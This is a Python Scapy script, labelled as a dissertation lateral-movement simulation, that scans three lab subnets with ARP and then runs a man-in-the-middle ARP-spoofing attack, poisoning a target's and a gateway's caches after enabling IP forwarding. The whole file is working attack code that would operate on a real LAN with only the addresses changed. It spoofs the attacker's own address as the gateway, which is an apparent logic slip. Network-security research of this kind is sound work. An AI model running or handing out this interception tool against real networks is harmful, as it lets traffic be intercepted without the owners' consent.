#!/usr/bin/env python3
"""
Lateral Movement Simulation using ARP Scanning and Spoofing
For academic dissertation purposes only.
"""

from scapy.all import Ether, ARP, sendp, getmacbyip, conf, srp, srp1
import time
import os
import sys

def get_mac(ip, interface='h1-eth0'):
    """Send an ARP request to get MAC address of an IP."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip),
                 timeout=2, verbose=False, iface=interface)
    if ans:
        return ans[0][1].hwsrc
    return None

def arp_scan(ip_range, interface='h1-eth0'):
    """Discover hosts in the network using ARP requests."""
    print(f"[*] Scanning {ip_range}")
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_range),
                 timeout=2, verbose=False, iface=interface)
    hosts = []
    for sent, received in ans:
        hosts.append({'ip': received.psrc, 'mac': received.hwsrc})
    return hosts

def arp_spoof(target_ip, gateway_ip, interface='h1-eth0', duration=10):
    """Send spoofed ARP replies to redirect traffic."""
    # Resolve MACs using explicit ARP requests
    target_mac = get_mac(target_ip, interface)
    gateway_mac = get_mac(gateway_ip, interface)
    if not target_mac or not gateway_mac:
        print(f"[-] Could not resolve MACs: target={target_mac}, gateway={gateway_mac}")
        return

    print(f"[+] Spoofing: {target_ip} (MAC {target_mac}) <-> {gateway_ip} (MAC {gateway_mac})")
    try:
        for _ in range(duration * 2):  # send every 0.5s
            # Tell target we are gateway
            sendp(Ether(dst=target_mac)/ARP(op=2, pdst=target_ip,
                    hwdst=target_mac, psrc=gateway_ip, hwsrc=conf.iface.mac),
                  iface=interface, verbose=False)
            # Tell gateway we are target
            sendp(Ether(dst=gateway_mac)/ARP(op=2, pdst=gateway_ip,
                    hwdst=gateway_mac, psrc=target_ip, hwsrc=conf.iface.mac),
                  iface=interface, verbose=False)
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass
    finally:
        # Restore ARP tables
        sendp(Ether(dst=target_mac)/ARP(op=2, pdst=target_ip,
                hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac),
              iface=interface, count=3, verbose=False)
        sendp(Ether(dst=gateway_mac)/ARP(op=2, pdst=gateway_ip,
                hwdst=gateway_mac, psrc=target_ip, hwsrc=target_mac),
              iface=interface, count=3, verbose=False)
        print("[+] ARP restored")

def lateral_movement():
    """Simulate attacker moving from Zone A to B to C."""
    print("=== Lateral Movement Simulation ===")
    # We assume the attacker is h1 (10.0.1.1)
    interface = 'h1-eth0'
    
    # Scan Zone A
    hosts_a = arp_scan("10.0.1.0/24", interface)
    print(f"[*] Found in Zone A: {[h['ip'] for h in hosts_a]}")
    
    # Scan Zone B
    hosts_b = arp_scan("10.0.2.0/24", interface)
    print(f"[*] Found in Zone B: {[h['ip'] for h in hosts_b]}")
    
    # Scan Zone C
    hosts_c = arp_scan("10.0.3.0/24", interface)
    print(f"[*] Found in Zone C: {[h['ip'] for h in hosts_c]}")

    # Now do ARP spoofing on a target in Zone A (e.g., h2)
    print("[*] Starting ARP spoofing attack on h2 (10.0.1.2)")
    arp_spoof('10.0.1.2', '10.0.1.1', interface, duration=8)

if __name__ == '__main__':
    # Enable IP forwarding (needed for MITM)
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    lateral_movement()
